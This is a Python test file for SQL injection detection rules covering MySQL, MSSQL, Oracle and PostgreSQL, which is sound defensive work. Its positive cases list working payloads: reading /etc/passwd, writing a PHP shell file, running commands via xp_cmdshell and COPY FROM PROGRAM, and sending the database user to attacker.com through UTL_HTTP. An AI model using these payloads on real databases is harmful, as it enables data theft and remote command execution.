"""Tests for DBMS-Specific SQL Injection detection rules."""

from ml.src.rules.rule_categories.dbms_specific_rules import (
    MSSQLSpecificRule,
    MySQLSpecificRule,
    OracleSpecificRule,
    PostgreSQLSpecificRule,
)


def test_mysql_specific_rule():
    """Verify detection of MySQL version comments and filesystem access."""
    rule = MySQLSpecificRule()

    positive_cases = [
        "SELECT * FROM tbl WHERE id = 1 /*!50000SELECT 1*/",
        "SELECT * FROM tbl WHERE id = 1 /*!SELECT 1*/",
        "SELECT LOAD_FILE('/etc/passwd')",
        "SELECT * FROM users INTO OUTFILE '/tmp/dump.txt'",
        "SELECT * FROM users INTO DUMPFILE '/var/www/shell.php'",
    ]
    for query in positive_cases:
        matches = rule.evaluate(query, query)
        assert len(matches) > 0, f"Failed to match: {query}"
        assert matches[0].rule_id == "RULE-SQLI-008"
        assert "MYSQL" in matches[0].dbms_scope


def test_mssql_specific_rule():
    """Verify detection of MSSQL xp_cmdshell, sp_executesql, and OPENROWSET."""
    rule = MSSQLSpecificRule()

    positive_cases = [
        "EXEC xp_cmdshell 'whoami'",
        "EXECUTE sp_executesql N'SELECT * FROM users'",
        "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=remotesrv;', 'SELECT 1')",
    ]
    for query in positive_cases:
        matches = rule.evaluate(query, query)
        assert len(matches) > 0, f"Failed to match: {query}"
        assert matches[0].rule_id == "RULE-SQLI-009"
        assert "MSSQL" in matches[0].dbms_scope


def test_oracle_specific_rule():
    """Verify detection of Oracle UTL_HTTP, UTL_FILE, and DBMS_PIPE."""
    rule = OracleSpecificRule()

    positive_cases = [
        "SELECT UTL_HTTP.REQUEST('http://attacker.com/'||user) FROM dual",
        "SELECT DBMS_PIPE.RECEIVE_MESSAGE('a', 5) FROM dual",
    ]
    for query in positive_cases:
        matches = rule.evaluate(query, query)
        assert len(matches) > 0, f"Failed to match: {query}"
        assert matches[0].rule_id == "RULE-SQLI-010"
        assert "ORACLE" in matches[0].dbms_scope


def test_postgresql_specific_rule():
    """Verify detection of PostgreSQL COPY FROM PROGRAM and pg_read_file."""
    rule = PostgreSQLSpecificRule()

    positive_cases = [
        "COPY cmd_exec FROM PROGRAM 'id'",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT lo_import('/etc/passwd')",
    ]
    for query in positive_cases:
        matches = rule.evaluate(query, query)
        assert len(matches) > 0, f"Failed to match: {query}"
        assert matches[0].rule_id == "RULE-SQLI-011"
        assert "POSTGRESQL" in matches[0].dbms_scope
